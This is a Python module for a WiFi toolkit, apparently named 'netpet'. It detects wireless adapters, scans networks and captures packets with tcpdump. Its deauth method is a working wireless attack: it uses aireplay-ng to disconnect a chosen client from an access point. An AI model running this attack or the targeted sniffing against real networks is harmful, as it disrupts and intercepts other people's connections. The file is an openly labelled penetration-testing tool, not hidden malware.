#!/usr/bin/env python3
"""
WiFi Protocol Handler
Handles WiFi scanning, sniffing, and attacks (deauth, jam)

Supports multiple WiFi adapters with intelligent selection:
- Panda PAU09 (MediaTek MT7610U): 2.4GHz + 5GHz, USB ID 0e8d:7610
- Ralink RT5370: 2.4GHz only, USB ID 148f:5370
"""

import subprocess
import re
import os
from typing import List, Dict, Optional, Tuple
from datetime import datetime
from dataclasses import dataclass


@dataclass
class WiFiAdapter:
    """Represents a WiFi adapter with its capabilities"""
    interface: str
    usb_id: Optional[str]  # vendor:product
    name: str
    driver: str
    supports_5ghz: bool
    supports_monitor: bool
    is_connected: bool = False
    connected_ssid: Optional[str] = None

    @property
    def short_id(self) -> str:
        """Last 4 chars of interface for display"""
        return self.interface[-4:] if len(self.interface) > 4 else self.interface


# Known WiFi adapter signatures
WIFI_ADAPTER_SIGNATURES = {
    '0e8d:7610': {
        'name': 'Panda PAU09 (MediaTek MT7610U)',
        'driver': 'mt76x0u',
        'supports_5ghz': True,
        'supports_monitor': True,
    },
    '148f:5370': {
        'name': 'Ralink RT5370',
        'driver': 'rt2800usb',
        'supports_5ghz': False,
        'supports_monitor': True,
    },
    '0bda:8812': {
        'name': 'Alfa AWUS036ACH',
        'driver': 'rtl8812au',
        'supports_5ghz': True,
        'supports_monitor': True,
    },
    '0bda:8813': {
        'name': 'Alfa AWUS036ACHM',
        'driver': 'rtl8812au',
        'supports_5ghz': True,
        'supports_monitor': True,
    },
}


class WiFiHandler:
    """Handles WiFi protocol operations with multi-adapter support"""

    def __init__(self, db_path: str = "/opt/netpet/db/grimoire.db"):
        self.db_path = db_path
        self.adapters: Dict[str, WiFiAdapter] = {}
        self._detect_adapters()
        # Primary interface - prefer 5GHz capable adapter
        self.interface = self._select_best_interface()
        # Keep for backwards compat
        self.all_interfaces = list(self.adapters.keys())

    def _get_interface_usb_id(self, interface: str) -> Optional[str]:
        """
        Get USB vendor:product ID for a network interface.
        Maps wlx9cefd5f95de2 -> 0e8d:7610
        """
        try:
            # Path: /sys/class/net/<iface>/device -> ../../usb1/1-1/1-1.2:1.0
            device_path = f"/sys/class/net/{interface}/device"
            if not os.path.exists(device_path):
                return None

            # Resolve symlink and go up to USB device
            real_path = os.path.realpath(device_path)

            # Look for idVendor and idProduct in parent directories
            # The USB device info is usually 2-3 levels up from the interface
            for _ in range(4):
                real_path = os.path.dirname(real_path)
                vendor_path = os.path.join(real_path, "idVendor")
                product_path = os.path.join(real_path, "idProduct")

                if os.path.exists(vendor_path) and os.path.exists(product_path):
                    with open(vendor_path) as f:
                        vendor = f.read().strip()
                    with open(product_path) as f:
                        product = f.read().strip()
                    return f"{vendor}:{product}"

            return None
        except Exception:
            return None

    def _get_interface_driver(self, interface: str) -> Optional[str]:
        """Get the driver name for a network interface"""
        try:
            driver_path = f"/sys/class/net/{interface}/device/driver"
            if os.path.islink(driver_path):
                return os.path.basename(os.readlink(driver_path))
            return None
        except Exception:
            return None

    def _get_interface_connection_status(self, interface: str) -> Tuple[bool, Optional[str]]:
        """Check if interface is connected and to what SSID"""
        try:
            result = subprocess.run(
                ["iw", "dev", interface, "link"],
                capture_output=True, text=True, timeout=5
            )
            if "Not connected" in result.stdout:
                return False, None

            # Parse SSID from output
            ssid_match = re.search(r'SSID:\s*(.+)', result.stdout)
            if ssid_match:
                return True, ssid_match.group(1).strip()
            return True, None
        except Exception:
            return False, None

    def _detect_adapters(self) -> None:
        """Detect all WiFi adapters with their capabilities"""
        self.adapters = {}

        try:
            result = subprocess.run(
                ["iw", "dev"],
                capture_output=True,
                text=True,
                timeout=5
            )

            for line in result.stdout.split('\n'):
                if 'Interface' in line:
                    match = re.search(r'Interface\s+([\w]+)', line)
                    if match:
                        iface = match.group(1)
                        # Skip monitor mode interfaces
                        if iface.endswith('mon'):
                            continue

                        # Get USB ID and lookup capabilities
                        usb_id = self._get_interface_usb_id(iface)
                        driver = self._get_interface_driver(iface)
                        is_connected, ssid = self._get_interface_connection_status(iface)

                        # Check if we know this adapter
                        if usb_id and usb_id in WIFI_ADAPTER_SIGNATURES:
                            sig = WIFI_ADAPTER_SIGNATURES[usb_id]
                            adapter = WiFiAdapter(
                                interface=iface,
                                usb_id=usb_id,
                                name=sig['name'],
                                driver=sig['driver'],
                                supports_5ghz=sig['supports_5ghz'],
                                supports_monitor=sig['supports_monitor'],
                                is_connected=is_connected,
                                connected_ssid=ssid
                            )
                        else:
                            # Unknown adapter - assume basic capabilities
                            adapter = WiFiAdapter(
                                interface=iface,
                                usb_id=usb_id,
                                name=f"Unknown WiFi ({usb_id or 'no USB ID'})",
                                driver=driver or "unknown",
                                supports_5ghz=False,  # Assume no 5GHz unless known
                                supports_monitor=True,  # Most adapters support this
                                is_connected=is_connected,
                                connected_ssid=ssid
                            )

                        self.adapters[iface] = adapter

        except Exception:
            pass

    def _select_best_interface(self, require_5ghz: bool = False) -> str:
        """
        Select the best WiFi interface for scanning.

        Priority:
        1. 5GHz capable adapter (can see both bands)
        2. Not currently connected (available for scanning)
        3. Any available adapter
        """
        if not self.adapters:
            return "wlan0"  # Fallback

        # Sort adapters by preference
        candidates = sorted(
            self.adapters.values(),
            key=lambda a: (
                a.supports_5ghz,  # 5GHz capable first
                not a.is_connected,  # Not connected preferred
            ),
            reverse=True
        )

        if require_5ghz:
            for adapter in candidates:
                if adapter.supports_5ghz:
                    return adapter.interface

        return candidates[0].interface if candidates else "wlan0"

    def get_adapters(self) -> List[Dict]:
        """Get list of all detected adapters with their info"""
        self._detect_adapters()  # Refresh
        return [
            {
                'interface': a.interface,
                'short_id': a.short_id,
                'usb_id': a.usb_id,
                'name': a.name,
                'driver': a.driver,
                'supports_5ghz': a.supports_5ghz,
                'supports_monitor': a.supports_monitor,
                'is_connected': a.is_connected,
                'connected_ssid': a.connected_ssid,
            }
            for a in self.adapters.values()
        ]

    def get_adapter_for_band(self, band: str = 'all') -> str:
        """
        Get appropriate adapter for specific band.

        Args:
            band: 'all', '5ghz', '2.4ghz'

        Returns:
            Interface name
        """
        if band == '5ghz':
            return self._select_best_interface(require_5ghz=True)
        return self._select_best_interface()

    def _detect_interface(self) -> str:
        """Detect primary wireless interface (legacy method)"""
        return self._select_best_interface()

    def _detect_all_interfaces(self) -> List[str]:
        """Detect ALL wireless interfaces (legacy method)"""
        return list(self.adapters.keys()) if self.adapters else ['wlan0']

    def _freq_to_channel(self, freq_mhz: int) -> Optional[int]:
        """Convert WiFi frequency (MHz) to channel number"""
        # 2.4 GHz band: 2412 MHz = Ch 1, 2417 = Ch 2, etc (5 MHz spacing)
        if 2412 <= freq_mhz <= 2484:
            if freq_mhz == 2484:
                return 14  # Japan only
            return (freq_mhz - 2412) // 5 + 1
        # 5 GHz band
        elif 5170 <= freq_mhz <= 5825:
            return (freq_mhz - 5000) // 5
        # 6 GHz band (WiFi 6E)
        elif 5955 <= freq_mhz <= 7115:
            return (freq_mhz - 5950) // 5
        return None

    def scan(self, target_mac: Optional[str] = None) -> List[Dict]:
        """
        Perform WiFi scan using arp-scan
        
        Args:
            target_mac: Optional MAC to filter for
        
        Returns:
            List of discovered devices
        """
        try:
            cmd = ["sudo", "arp-scan", "--localnet", "--plain"]
            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=30
            )
            
            devices = []
            for line in result.stdout.split('\n'):
                match = re.match(
                    r'([0-9]+\.[0-9]+\.[0-9]+\.[0-9]+)\s+([0-9a-fA-F:]+)\s+(.*)',
                    line
                )
                if match:
                    ip, mac, vendor = match.groups()
                    mac = mac.upper()
                    
                    # Filter by target if specified
                    if target_mac and mac != target_mac.upper():
                        continue
                    
                    devices.append({
                        "mac": mac,
                        "ip": ip,
                        "vendor": vendor.strip(),
                        "protocol": "wifi",
                        "timestamp": datetime.now().isoformat(),
                        "interface": self.interface
                    })
            
            return devices
        
        except subprocess.TimeoutExpired:
            print("WiFi scan timed out")
            return []
        except Exception as e:
            print(f"WiFi scan error: {e}")
            return []
    
    def _ensure_managed_mode(self) -> bool:
        """Ensure interface is in managed mode for scanning"""
        try:
            # Check current mode
            result = subprocess.run(
                ["iwconfig", self.interface],
                capture_output=True,
                text=True,
                timeout=5
            )
            if "Mode:Monitor" in result.stdout:
                # Switch to managed mode
                subprocess.run(["sudo", "ip", "link", "set", self.interface, "down"], timeout=5)
                subprocess.run(["sudo", "iw", self.interface, "set", "type", "managed"], timeout=5)
                subprocess.run(["sudo", "ip", "link", "set", self.interface, "up"], timeout=5)
                import time
                time.sleep(1)
            return True
        except Exception as e:
            print(f"Failed to set managed mode: {e}")
            return False

    def scan_detailed(self) -> List[Dict]:
        """
        Detailed WiFi scan using iw
        Returns SSIDs, channels, encryption, signal strength
        """
        try:
            # Ensure we're in managed mode for scanning
            self._ensure_managed_mode()

            result = subprocess.run(
                ["sudo", "iw", self.interface, "scan"],
                capture_output=True,
                text=True,
                timeout=30
            )

            networks = []
            current_network = {}

            for line in result.stdout.split('\n'):
                line_stripped = line.strip()

                if line_stripped.startswith('BSS '):
                    # Save previous network
                    if current_network and current_network.get('bssid'):
                        networks.append(current_network)
                    # Extract BSSID - format: BSS 0e:fe:7b:8c:d3:12(on wlx...)
                    bss_part = line_stripped.split()[1]
                    bssid = bss_part.split('(')[0].upper()  # Split on ( to remove interface part
                    current_network = {
                        "bssid": bssid,
                        "mac": bssid,
                        "protocol": "wifi",
                        "timestamp": datetime.now().isoformat()
                    }

                elif 'SSID:' in line_stripped and current_network:
                    ssid = line_stripped.split('SSID:')[1].strip()
                    current_network['ssid'] = ssid if ssid else None

                elif 'freq:' in line_stripped and current_network:
                    freq = re.search(r'freq:\s*(\d+)', line_stripped)
                    if freq:
                        freq_mhz = int(freq.group(1))
                        current_network['frequency'] = freq_mhz
                        # Derive channel from frequency if not already set
                        if 'channel' not in current_network:
                            current_network['channel'] = self._freq_to_channel(freq_mhz)

                elif 'signal:' in line_stripped and current_network:
                    sig = re.search(r'signal:\s*([-\d.]+)', line_stripped)
                    if sig:
                        current_network['signal_strength'] = float(sig.group(1))

                # Extract channel from DS Parameter set (2.4GHz)
                elif 'DS Parameter set: channel' in line_stripped and current_network:
                    ch = re.search(r'channel\s+(\d+)', line_stripped)
                    if ch:
                        current_network['channel'] = int(ch.group(1))

                elif ('RSN:' in line_stripped or 'WPA:' in line_stripped) and current_network:
                    if 'encryption' not in current_network:
                        current_network['encryption'] = []
                    if 'RSN:' in line_stripped:
                        current_network['encryption'].append('WPA2')
                    elif 'WPA:' in line_stripped:
                        current_network['encryption'].append('WPA')

            # Add last network
            if current_network and current_network.get('bssid'):
                networks.append(current_network)

            # Convert encryption list to string, filter out bad entries
            valid_networks = []
            for net in networks:
                # Skip networks with invalid BSSID
                bssid = net.get('bssid', '')
                if not bssid or ':' not in bssid or len(bssid.replace(':', '')) != 12:
                    continue
                if 'encryption' in net and net['encryption']:
                    net['encryption'] = '/'.join(sorted(set(net['encryption'])))
                else:
                    net['encryption'] = 'Open'
                valid_networks.append(net)

            return valid_networks

        except Exception as e:
            print(f"Detailed WiFi scan error: {e}")
            return []

    def scan_detailed_with_interface(self, interface: str) -> List[Dict]:
        """
        Scan WiFi networks using a specific interface.

        Args:
            interface: Network interface name (e.g., wlx9cefd5f95de2)

        Returns:
            List of network dicts with adapter info included
        """
        try:
            result = subprocess.run(
                ["sudo", "iw", interface, "scan"],
                capture_output=True,
                text=True,
                timeout=30
            )

            networks = []
            current_network = {}

            for line in result.stdout.split('\n'):
                line_stripped = line.strip()

                if line_stripped.startswith('BSS '):
                    if current_network and current_network.get('bssid'):
                        networks.append(current_network)
                    bss_part = line_stripped.split()[1]
                    bssid = bss_part.split('(')[0].upper()
                    current_network = {
                        "bssid": bssid,
                        "mac": bssid,
                        "protocol": "wifi",
                        "timestamp": datetime.now().isoformat(),
                        "scanned_by": interface,  # Track which adapter found this
                    }

                elif 'SSID:' in line_stripped and current_network:
                    ssid = line_stripped.split('SSID:')[1].strip()
                    current_network['ssid'] = ssid if ssid else None

                elif 'freq:' in line_stripped and current_network:
                    freq = re.search(r'freq:\s*(\d+)', line_stripped)
                    if freq:
                        freq_mhz = int(freq.group(1))
                        current_network['frequency'] = freq_mhz
                        current_network['band'] = '5GHz' if freq_mhz > 4000 else '2.4GHz'
                        if 'channel' not in current_network:
                            current_network['channel'] = self._freq_to_channel(freq_mhz)

                elif 'signal:' in line_stripped and current_network:
                    sig = re.search(r'signal:\s*([-\d.]+)', line_stripped)
                    if sig:
                        current_network['signal_strength'] = float(sig.group(1))

                elif 'DS Parameter set: channel' in line_stripped and current_network:
                    ch = re.search(r'channel\s+(\d+)', line_stripped)
                    if ch:
                        current_network['channel'] = int(ch.group(1))

                elif ('RSN:' in line_stripped or 'WPA:' in line_stripped) and current_network:
                    if 'encryption' not in current_network:
                        current_network['encryption'] = []
                    if 'RSN:' in line_stripped:
                        current_network['encryption'].append('WPA2')
                    elif 'WPA:' in line_stripped:
                        current_network['encryption'].append('WPA')

            if current_network and current_network.get('bssid'):
                networks.append(current_network)

            # Clean up encryption
            valid_networks = []
            for net in networks:
                bssid = net.get('bssid', '')
                if not bssid or ':' not in bssid or len(bssid.replace(':', '')) != 12:
                    continue
                if 'encryption' in net and net['encryption']:
                    net['encryption'] = '/'.join(sorted(set(net['encryption'])))
                else:
                    net['encryption'] = 'Open'
                valid_networks.append(net)

            return valid_networks

        except Exception as e:
            print(f"Scan error on {interface}: {e}")
            return []

    def scan_all_adapters(self) -> Dict:
        """
        Scan WiFi networks using ALL available adapters.
        Aggregates results, deduplicating by BSSID but keeping best signal.

        Returns:
            Dict with 'networks' list and 'adapters_used' info
        """
        self._detect_adapters()  # Refresh adapter list

        all_networks: Dict[str, Dict] = {}  # BSSID -> network info
        adapters_used = []

        for interface, adapter in self.adapters.items():
            try:
                networks = self.scan_detailed_with_interface(interface)
                adapters_used.append({
                    'interface': interface,
                    'name': adapter.name,
                    'networks_found': len(networks),
                    'supports_5ghz': adapter.supports_5ghz,
                })

                for net in networks:
                    bssid = net['bssid']
                    if bssid not in all_networks:
                        all_networks[bssid] = net
                    else:
                        # Keep the one with better signal
                        existing_signal = all_networks[bssid].get('signal_strength', -100)
                        new_signal = net.get('signal_strength', -100)
                        if new_signal > existing_signal:
                            all_networks[bssid] = net

            except Exception as e:
                adapters_used.append({
                    'interface': interface,
                    'name': adapter.name,
                    'error': str(e),
                })

        return {
            'networks': list(all_networks.values()),
            'adapters_used': adapters_used,
            'total_networks': len(all_networks),
        }

    def get_interface_capabilities(self) -> List[Dict]:
        """
        Get capabilities of all detected WiFi interfaces.

        Returns:
            List of adapter capability dicts
        """
        self._detect_adapters()

        capabilities = []
        for interface, adapter in self.adapters.items():
            cap = {
                'interface': interface,
                'short_id': adapter.short_id,
                'name': adapter.name,
                'usb_id': adapter.usb_id,
                'driver': adapter.driver,
                'bands': [],
                'features': [],
                'status': 'connected' if adapter.is_connected else 'available',
            }

            # Add bands
            cap['bands'].append('2.4GHz')
            if adapter.supports_5ghz:
                cap['bands'].append('5GHz')

            # Add features
            if adapter.supports_monitor:
                cap['features'].append('monitor_mode')
            cap['features'].append('managed_mode')  # All adapters support this

            if adapter.is_connected:
                cap['connected_to'] = adapter.connected_ssid

            capabilities.append(cap)

        return capabilities

    def sniff(self, duration: int = 60, target_mac: Optional[str] = None,
            output_file: Optional[str] = None) -> Dict:
        """
        Capture network packets using tcpdump

        NOTE: For LAN device capture, we use the primary network interface (ethernet/bridge)
        since that's where traffic flows. WiFi monitor mode capture is separate.

        Args:
            duration: Capture duration in seconds
            target_mac: Optional MAC to filter
            output_file: Path to save pcap file

        Returns:
            Capture metadata
        """
        if not output_file:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            output_file = f"/opt/netpet/captures/wifi_{timestamp}.pcap"

        # Detect the best interface for capture
        # Priority: end0 (ethernet) > br-* (bridge) > wlan*
        capture_interface = self._get_capture_interface()

        try:
            # Build tcpdump command with timeout wrapper
            # Using 'timeout' command is more reliable than tcpdump's -G/-W flags
            cmd = [
                "timeout", str(duration),
                "tcpdump",
                "-i", capture_interface,
                "-w", output_file
            ]

            if target_mac:
                # Filter for specific MAC (either direction)
                # Note: If device is idle, no packets will be captured
                cmd.append(f"ether host {target_mac}")

            # Run capture - timeout command will kill tcpdump after duration
            subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=duration + 10
            )

            # Get file size
            import os
            file_size = os.path.getsize(output_file) if os.path.exists(output_file) else 0

            # Count packets if we got any
            packet_count = 0
            if file_size > 24:  # More than just pcap header
                try:
                    count_result = subprocess.run(
                        ["tcpdump", "-r", output_file, "-c", "1000000", "--count"],
                        capture_output=True, text=True, timeout=10
                    )
                    # Parse "X packets" from output
                    if count_result.stdout:
                        match = re.search(r'(\d+)\s+packet', count_result.stdout + count_result.stderr)
                        if match:
                            packet_count = int(match.group(1))
                except:
                    pass

            return {
                "status": "complete",
                "file_path": output_file,
                "file_size_bytes": file_size,
                "packet_count": packet_count,
                "duration_seconds": duration,
                "target_mac": target_mac,
                "interface": capture_interface
            }

        except subprocess.TimeoutExpired:
            # tcpdump was killed by timeout - file might still have data
            import os
            file_size = os.path.getsize(output_file) if os.path.exists(output_file) else 0
            return {
                "status": "timeout",
                "file_path": output_file,
                "file_size_bytes": file_size,
                "duration_seconds": duration,
                "interface": capture_interface
            }
        except Exception as e:
            return {
                "status": "error",
                "error": str(e),
                "interface": capture_interface
            }

    def _get_capture_interface(self) -> str:
        """
        Get the best interface for packet capture.
        For LAN capture, we want the primary network interface (where traffic flows).
        """
        try:
            # Check for common interfaces in priority order
            candidates = ['end0', 'eth0', 'enp0s3']  # ethernet first

            # Also check for bridge interfaces
            result = subprocess.run(
                ["ip", "link", "show"],
                capture_output=True, text=True, timeout=5
            )

            for line in result.stdout.split('\n'):
                # Look for interfaces that are UP
                if 'state UP' in line:
                    # Extract interface name
                    match = re.search(r'^\d+:\s+(\S+):', line)
                    if match:
                        iface = match.group(1)
                        # Skip virtual/docker interfaces
                        if iface.startswith(('veth', 'docker', 'lo', 'tailscale')):
                            continue
                        # Prefer ethernet over wifi for LAN capture
                        if iface.startswith(('end', 'eth', 'enp')):
                            return iface
                        candidates.append(iface)

            # Return first candidate that exists and is UP
            for iface in candidates:
                check = subprocess.run(
                    ["ip", "link", "show", iface],
                    capture_output=True, timeout=2
                )
                if check.returncode == 0 and 'state UP' in check.stdout.decode():
                    return iface

            # Fallback to eth0
            return "eth0"

        except Exception:
            return "eth0"
    
    def deauth(self, target_mac: str, ap_mac: str, count: int = 10) -> Dict:
        """
        Send deauth packets (requires monitor mode)

        Args:
            target_mac: Target device MAC
            ap_mac: Access Point MAC
            count: Number of deauth packets

        Returns:
            Result dict
        """
        try:
            # Check if aireplay-ng is available
            check = subprocess.run(['which', 'aireplay-ng'], capture_output=True)
            if check.returncode != 0:
                return {
                    "status": "error",
                    "message": "aireplay-ng not installed. Run: sudo apt-get install aircrack-ng"
                }

            # Get current interface state
            iw_result = subprocess.run(['iw', 'dev'], capture_output=True, text=True)

            # Check if interface is already in monitor mode
            base_iface = self.interface
            monitor_iface = None

            # Look for existing monitor interface
            for line in iw_result.stdout.split('\n'):
                if 'Interface' in line and 'type monitor' in iw_result.stdout:
                    match = re.search(r'Interface\s+([\w]+)', line)
                    if match:
                        iface = match.group(1)
                        # Check if this interface is in monitor mode
                        if 'monitor' in iw_result.stdout[iw_result.stdout.find(iface):iw_result.stdout.find(iface)+200]:
                            monitor_iface = iface
                            break

            # If no monitor interface, create one
            if not monitor_iface:
                # CRITICAL: Kill NetworkManager and wpa_supplicant FIRST
                # These interfere with monitor mode on Panda Wireless and other adapters
                try:
                    subprocess.run(
                        ['sudo', 'airmon-ng', 'check', 'kill'],
                        capture_output=True,
                        text=True,
                        timeout=10
                    )
                except Exception as e:
                    # Non-fatal if this fails, continue anyway
                    pass

                # Start monitor mode on base interface
                subprocess.run(
                    ['sudo', 'airmon-ng', 'start', base_iface],
                    capture_output=True,
                    text=True,
                    timeout=10
                )

                # Re-check for monitor interface
                iw_result = subprocess.run(['iw', 'dev'], capture_output=True, text=True)
                for line in iw_result.stdout.split('\n'):
                    if 'Interface' in line:
                        match = re.search(r'Interface\s+([\w]+)', line)
                        if match:
                            iface = match.group(1)
                            if 'mon' in iface or 'monitor' in iw_result.stdout[iw_result.stdout.find(iface):]:
                                monitor_iface = iface
                                break

                if not monitor_iface:
                    return {
                        "status": "error",
                        "message": f"Failed to create monitor interface from {base_iface}"
                    }

            # Execute deauth attack
            cmd = [
                'sudo', 'aireplay-ng',
                '--deauth', str(count),
                '-a', ap_mac.upper(),
                '-c', target_mac.upper(),
                monitor_iface
            ]

            result = subprocess.run(cmd, capture_output=True, text=True, timeout=30)

            # Stop monitor mode (only if we created it)
            subprocess.run(['sudo', 'airmon-ng', 'stop', monitor_iface],
                        capture_output=True, timeout=10)

            if result.returncode == 0:
                return {
                    "status": "success",
                    "packets_sent": count,
                    "target": target_mac,
                    "ap": ap_mac,
                    "output": result.stdout
                }
            else:
                return {
                    "status": "error",
                    "message": result.stderr or "Deauth failed",
                    "output": result.stdout
                }

        except subprocess.TimeoutExpired:
            return {"status": "error", "message": "Deauth timed out"}
        except Exception as e:
            return {"status": "error", "message": str(e)}
    
    def jam(self, channel: int, duration: int = 60) -> Dict:
        """
        Jam WiFi channel (requires specialized hardware)
        
        Args:
            channel: WiFi channel to jam
            duration: Duration in seconds
        
        Returns:
            Result dict
        """
        return {
            "status": "not_implemented",
            "message": "Jamming requires specialized hardware (e.g., Flipper Zero)"
        }